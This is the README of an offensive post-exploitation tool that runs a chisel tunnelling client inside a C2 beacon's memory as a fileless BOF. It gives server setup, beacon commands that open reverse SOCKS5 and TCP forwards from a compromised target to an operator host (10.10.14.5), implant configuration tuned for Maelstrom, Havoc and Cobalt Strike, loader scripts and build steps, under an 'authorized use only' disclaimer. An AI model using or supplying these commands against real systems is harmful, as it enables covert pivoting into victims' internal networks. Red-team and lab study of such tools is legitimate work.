# chisel-BOF

**In-memory [chisel](https://github.com/jpillora/chisel) v3 client running inside your beacon as a Coffee COFF `.o` — no `chisel.exe` on disk, no child process.**

`chisel-BOF` is a port of [`chisel-bof`](https://github.com/ctrgrb/chisel-bof) built and tested for **Maelstrom's CoffeeLdr** (Havoc-compatible BOF loader). It embeds chisel's SSH-over-WebSocket-over-TLS transport and SOCKS5 / TCP port-forward engine directly in the beacon process on a background Coffee thread, so the main C2 thread keeps answering tasks while the tunnel is up.

- **Fileless and processless:** one in-memory COFF `.o`, zero files dropped on the target, zero child processes spawned.
- **Full chisel remotes:** reverse SOCKS5 (`R:socks`, `R:ip:port:socks`) and reverse TCP port forwards (`R:port:host:dest`).
- **TLS built in (Mbed TLS 3.6.7):** connects to a stock `chisel server` with TLS. Self-signed certificates work (`MBEDTLS_SSL_VERIFY_NONE`).
- **x64 only**, tested live on **Windows 10 22H2 (build 19045)** with Maelstrom Demon and stock `chisel server` 1.11.7.

> **Authorized use only.** For red-team engagements and labs you have permission to operate.

## C2 compatibility at a glance

| C2 | Status | How to load / run |
|---|---|---|
| **Maelstrom** (CoffeeLdr) | **Tested live** (Windows 10 22H2, PASS) | Load `chisel-bof.py` (Script Manager or `mop.py script load`) → `chisel-bof run "..."` (alias `chiselbof`) |
| **Havoc** (CoffeeLdr family) | Untested here (same loader lineage) | Try `chisel-bof.py` (has `from havoc import ...` fallback) on a non-production session, or run the `.o` via `InlineExecute` with `Threaded=True` and a single `z` argument record. Needs non-stomp BOF memory allocation for a ~1.8 MB `.o`. |
| **Cobalt Strike 4.x** | **`.cna` loader included — untested on a live CS instance** | Load `chisel-bof.cna` in Script Manager → `chisel-bof <url> <remotes> [flags]`. See dedicated section below. |

Havoc and Cobalt Strike sections below explain what was checked locally vs what is still unverified on live C2s.

---

## Quick start (prebuilt)

A ready-to-use prebuilt object is committed at [`[Releases/objects](https://github.com/DonMorpheus/chisel-BOF/releases/tag/objects) (`chisel-bof.coffee.x64.o`, `SHA256SUMS`)`]([Releases/objects](https://github.com/DonMorpheus/chisel-BOF/releases/tag/objects) (`chisel-bof.coffee.x64.o`, `SHA256SUMS`)) — you don't need mingw or Mbed TLS to use it.

### 1. Start a TLS chisel server

`chisel-BOF` always performs a TLS handshake (`http://` URLs only change the default port and `Host:` header). Plain non-TLS `chisel server` will be rejected by the TLS handshake.

```bash
openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 30 -subj "/CN=chisel"
chisel server --host 0.0.0.0 --port 8443 --reverse --tls-cert cert.pem --tls-key key.pem
```

### 2. Load the loader script

In **Maelstrom**: load `chisel-bof.py` in Script Manager, or via MOP:

```bash
python3 tools/mop.py script load /path/to/chisel-bof.py
```

Commands registered: **`chisel-bof`** (alias **`chiselbof`**). If you use another script host that imports `Demon`/`RegisterCommand` from `maelstrom` or `havoc`, it works out of the box (`Packer` has a built-in fallback).

### 3. Run it on an x64 session

Reverse SOCKS5 listening on `127.0.0.1:1080` of the **chisel server**, exiting from the **target** machine:

```text
chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:1080:socks --max-retry-count 5"
```

Custom local bind on the chisel server (useful when `1080` is already taken — e.g. by a C2's own SOCKS proxy):

```text
chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:18090:socks --max-retry-count 5"
```

Reverse TCP port forward (bind `127.0.0.1:13389` on the chisel server → connect to `internal-host:3389` **from the target's network**):

```text
chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:13389:internal-host:3389 --max-retry-count 5"
```

Use it from Kali through the reverse SOCKS5:

```bash
curl --socks5-hostname 127.0.0.1:18090 http://internal-service/
proxychains -q curl http://internal-service/   # with socks5 127.0.0.1 18090 in proxychains.conf
```

From CLI (`mop.py`):

```bash
python3 tools/mop.py <demonID> chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:18090:socks --max-retry-count 5"
```

`chisel-bof help` prints local help (no task sent to the target).

---

## Beacon implant configuration (important)

The `.o` is ~1.8 MB and allocates a 20 MiB TLS/bignum arena with `VirtualAlloc`. Two settings in the **implant config** matter — tested live:

| Setting | What happens | Recommendation |
|---|---|---|
| **Memory allocation (`Injection.Alloc`)** | With `Module stomp` (`SEC_IMAGE` stomp), a large `.o` returns `Failed to execute object file` (`COULD_NO_RUN`) or **crashes the Demon process** (`0xc0000005`). | Set **`Native/Syscall`** (`NtAllocateVirtualMemory`) — verified live. |
| **UET mode (`UET`)** | Tested with `UET: false`. Default MOP payload config forces `UetMode=1` when `Sleep Technique` is `WaitCrypt` **and** syscall is `Indirect (match stub)` (even with `"UET": false`). | Set `UET: false` **and** non-`WaitCrypt` sleep technique / non-`match stub` syscall. |

Example building a compatible Maelstrom payload via MOP:

```bash
python3 tools/mop.py payload -l <listener_name> --sleep 2 --jitter 0 \
  --sleep-tech none --syscall indirect \
  --config '{"UET":false,"Injection":{"Alloc":"Native/Syscall"}}' \
  -o ./agent-chb.exe --save client
```

For **Maelstrom `dotnet inline-execute`** the `UetMode=0` requirement is even stricter: `CommandAssemblyInlineExecute` refuses to run .NET at all when `UetMode` or `UET_HIT`/`UET_EAMSI` is set.

---

## Remotes and flags cheat sheet

| Remote / flag | Meaning |
|---|---|
| `R:socks` | Reverse SOCKS5 on chisel server default port (`1080`) |
| `R:127.0.0.1:PORT:socks` | Reverse SOCKS5 bound to `127.0.0.1:PORT` on the **chisel server** (verified live) |
| `R:PORT:DEST_HOST:DEST_PORT` | Reverse TCP port forward: listener on chisel server `PORT`, connection to `DEST_HOST:DEST_PORT` made from the target |
| without `R:` (e.g. `socks`) | Bind on the **client** side (inside the target machine) — see chisel docs |
| `--auth user:pass` | Chisel auth (`--auth` is never printed in cleartext in logs or task labels — masked as `user:***`) |
| `--max-retry-count N` | Stop reconnecting after `N` failed attempts — lets `go()` return and clean up |

---

## Lifecycle, output and stopping

- **Threaded:** runs via `InlineExecute(..., Threaded=True)`. The Demon main thread returns immediately; tasks like `getuid` or `socks` continue to work on the same session while the tunnel is running (verified live).
- **Console output:** startup and error diagnostics are sent with `BeaconPrintf(0x0, ...)` and arrive as console output without secrets.
- **Task state in MOP:** while `go()` loops, the MOP `bof` task remains `state=sent` (there is no `"BOF execution completed"` until `go()` returns). Short subsequent tasks still complete normally.
- **Clean stop (verified live):** close the chisel server and give the client `--max-retry-count N`. After retries run out, `go()` returns, the task transitions to `state=done` (`BOF execution completed`), `CoffeeCleanup` frees the COFF memory and **Demon stays alive**.
- **Abrupt stop:** kill the Demon process. `job kill` does **not** kill Coffee BOF threads, and there is no `BeaconRegisterCallback` timer loop.

---

## Cobalt Strike (Aggressor `.cna` loader — UNTESTED on live CS)

The repository includes [`chisel-bof.cna`](chisel-bof.cna) so Cobalt Strike operators can load the prebuilt `.o` directly without Maelstrom's Python script host. Built per the official Aggressor BOF pattern (`openf`/`readb` via `script_resource`, `bof_pack`, `beacon_inline_execute` — see the [Cobalt Strike BOF + Aggressor documentation](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/beacon-object-files_with-aggressor-script.htm)).

1. Clone or download this repo keeping the layout (`chisel-bof.cna` next to `[Releases/objects](https://github.com/DonMorpheus/chisel-BOF/releases/tag/objects) (`chisel-bof.coffee.x64.o`, `SHA256SUMS`)`).
2. In Cobalt Strike client: **Cobalt Strike → Script Manager → Load → `chisel-bof.cna`**.
3. On an **x64 Beacon** run:
   ```text
   chisel-bof help
   chisel-bof https://10.10.14.5:8443 R:127.0.0.1:18090:socks --max-retry-count 5
   ```
4. Server must speak TLS (`chisel server --host 0.0.0.0 --port 8443 --reverse --tls-cert cert.pem --tls-key key.pem`).

What was verified locally for the CS path:
- **Argument format:** CS `bof_pack($bid, "z", $cmdline)` produces a single `[u32 len+1][string\0]` record. `go()`'s `pe_args` first tries header-prefixed form and falls back to headerless record-list form (`use_hdr=0`), which consumes this single-record buffer cleanly and then tokenizes the string (`pe_tokenize`). Both layouts were verified against the parser logic.
- **Imports & callbacks:** `.o` uses only `__imp_BeaconPrintf` (type `0` = `CALLBACK_OUTPUT`), `__imp_KERNEL32$*` and `__imp_WS2_32$*` — no Maelstrom-specific `Instance` or custom Demon API imports.
- **No credential leak in task log:** the `.cna` logs a generic `btask` label (command arguments and any `--auth` password are not written to CS task history) and passes the raw command line only inside `bof_pack`.

What is **not** verified on Cobalt Strike (read before running on an important session):
- **Never executed against a live Cobalt Strike Beacon.** Use a disposable/lab Beacon first.
- **BOF job lifetime & memory cleanup:** chisel-BOF runs a persistent loop inside `go()`. With `beacon_inline_execute` Beacon's BOF loader keeps the COFF mapped until `go()` returns. If an operator force-kills the BOF job (`job kill` / stopping post-ex jobs) while the thread is still running, or if the CS loader reclaims memory after timeout, the process can crash. Treat it like other long-lived BOFs: prefer a dedicated Beacon and `--max-retry-count N` + server shutdown for clean exit.
- **31-section COFF layout:** this `.o` keeps separate `.rdata$.refptr.*` sections (with `LINK_ONCE_DISCARD` flags) and section-symbol relocations produced for CoffeeLdr. If your CS build merges/skips COMDAT sections differently, test in a lab first — report an issue with the exact error/crash and we can ship a section-merged `.o` variant.
- **Output timing:** `BeaconPrintf` output from a running BOF is delivered by Beacon on its normal callbacks — with a long Beacon `sleep`, startup logs appear at the next check-in. Use `sleep 1`–`5` briefly while connecting, then increase if desired.
- **Post-exploitation memory settings:** if your Malleable C2 `post-ex` config forces module-stomped allocations for BOFs, avoid them for a ~1.8 MB `.o` (see the Maelstrom module-stomp issue above).

## Using without `chisel-bof.py` (raw BOF)

`go` expects standard packed BOF arguments: one length-prefixed string record holding the whole command line. The entry point itself tokenizes it (`pe_tokenize`), so dashed flags like `--auth` are safe. Both CS-style header (`u32 = size of remainder`) and headerless buffers are accepted by `pe_args`. Always run **threaded**.

Python `Packer` (as used by the script):

```python
from struct import pack

packer = Packer()                  # host-provided, or your own Packer
packer.addstr("https://10.10.14.5:8443 R:127.0.0.1:1080:socks --max-retry-count 5")
# Equivalent raw buffer for one string record:
# payload = "https://...".encode()
# raw = pack("<L", 4 + len(payload) + 1) + pack("<L", len(payload) + 1) + payload + b"\x00"

# Maelstrom / Havoc Python API:
# demon.InlineExecute(TaskID, "go", "/path/to/chisel-bof.coffee.x64.o", packer.getbuffer(), True)
```

---

## Build from source

Requirements on Kali/Debian: `x86_64-w64-mingw32-gcc`, `x86_64-w64-mingw32-ld` (binutils-mingw), `objcopy`/`strip` (same binutils package), `python3`, `curl`, `sha256sum`.

```bash
./build.sh
```

`build.sh` is self-contained:
- downloads pinned **Mbed TLS v3.6.7** from GitHub and checks SHA256 (`7312b70b067b6a271961c8d36c3b8f9ba3e86fe6b26f18af13cd70430ee52ed1`);
- compiles Mbed TLS `library/*.c` (minus `platform.c`) plus the port files with mingw (`-fpic -fno-stack-protector -mno-stack-arg-probe` etc.);
- links everything with `ld -r` against `libgcc.a` into one object;
- runs `tools/map_and_audit.py` to produce `[Releases/objects](https://github.com/DonMorpheus/chisel-BOF/releases/tag/objects) (`chisel-bof.coffee.x64.o`, `SHA256SUMS`)` and fails on any failed structural audit.

---

## What had to change for Maelstrom's CoffeeLdr

These details are specific to the Havoc/Maelstrom `CoffeeLdr.c` loader and differ from typical standalone BOF loaders — useful reading if you port other complex libraries to this loader:

1. **Internal relocations must target *section symbols*, not function symbols (`fold_relocs_to_sections`).**
   `CoffeeLdr` iterates relocations and calls `CoffeeProcessSymbol` for every target symbol. For a non-`__imp_` symbol with `Type == 0x20` (`SYMBOL_IS_A_FUNCTION`) it falls through to `Symbol not found: <name>` and aborts. And for internal symbols with `FuncPtr == NULL` it computes `SecMap[SectionNumber - 1].Ptr + in-place addend` — **ignoring `Symbol->Value`**.
   After `ld -r` + `strip`, internal calls point straight at function symbols. The build script therefore rewrites every local relocation (`SectionNumber > 0`) to that section's section-symbol (`Value == 0`, `Type == 0`, `StorageClass == 3`) and adds `Symbol->Value` into the in-place addend (for `REL32`, `ADDR32NB` and `ADDR64` — ~11,884 relocations in this `.o`). `__imp_*` import relocations are untouched.

2. **Imports must use `__declspec(dllimport)` (indirect `FF 15`/`FF 25` calls, never direct `E8`/`E9`).**
   For `__imp_` symbols the loader stores the resolved address in a pointer slot (`FunMap`) and writes a `REL32` relocation pointing **at that slot**. A direct `call` (`E8`) would jump into data. Only `BeaconPrintf` (`__imp_BeaconPrintf`, from `BeaconApi`) and Win32/Winsock `__imp_KERNEL32$*` / `__imp_WS2_32$*` symbols are used — the audit rejects anything else.

3. **`.bss` must be backed by raw file bytes (`.bssdat`).**
   `CoffeeLdr` maps sections by `SizeOfRawData` and packs them contiguously into a single `VirtualAlloc` block (`NextBase += SizeOfRawData`, page-aligned). Unbacked `.bss` (`SizeOfRawData == 0` or `PointerToRawData == 0`) overlaps neighbouring sections. The build script turns `.bss` into `.bssdat` with `SizeOfRawData` zero bytes appended at the end of the file (symbol and string table offsets unchanged).

4. **No CRT — self-contained arena allocator.**
   Mbed TLS and buffers allocate from a 20 MiB first-fit/coalescing arena obtained once via `VirtualAlloc` (plus bitmap), instead of linking `msvcrt`. `VirtualAlloc` calls also back the TLS buffers (`tun_bufs_ensure`).

5. **TLS always on, `VERIFY_NONE`.**
   Upstream `stock.c` always runs `mbedtls_ssl_handshake` — `http://` only affects default port and `Host:`. Certificates are not chain-verified (`MBEDTLS_SSL_VERIFY_NONE`), which is why self-signed certs work out of the box.

`src/stock_coffee.patch` and `src/sshtun_coffee.patch` contain the source diffs against upstream commit `e6b24c33`.

---

## Tested matrix and limitations

- **Live verified:** Windows 10 Pro 22H2 (`19045`), x64 Demon (High IL, medium IL should also work — outbound TCP/TLS needs no admin), `Injection.Alloc = Native/Syscall`, `UET = false`. Server: stock `chisel server` **1.11.7** with `--reverse --tls-cert --tls-key` (self-signed). Client inside `.o`: **1.12.1** (server logs an informational version-mismatch line; tunnelling works). Verified SOCKS5 traffic exiting from target IP and clean thread teardown after `--max-retry-count`.
- **x64 only.** No x86 build.
- **Stability caveat (inherent to in-process tunnels):** the tunnel lives in your beacon's process memory. If Demon dies or crashes, the tunnel dies with it — use a dedicated session if you can afford one.
- `tests/coffee_sim.c` is a local Wine test harness used during early bring-up; full `go()` behaviour under Wine's `ntdll`/`ws2_32` layer hit Wine-specific fd issues, which is why verification was done on native Windows 10.

## License

- Port code, loader script and build/audit scripts: **MIT License** — see [`LICENSE`](LICENSE) (`DonMorpheus`, with `chisel-bof contributors` copyright retained).
- Based on [`ctrgrb/chisel-bof`](https://github.com/ctrgrb/chisel-bof) — **MIT License**.
- Implements chisel protocol — [`jpillora/chisel`](https://github.com/jpillora/chisel), **MIT License**.
- Prebuilt `.o` statically links **Mbed TLS 3.6.7**, distributed here under its **Apache-2.0** license option (Mbed TLS is dual Apache-2.0 OR GPL-2.0-or-later). See [`NOTICE`](NOTICE) and [`LICENSES/Apache-2.0.txt`](LICENSES/Apache-2.0.txt).
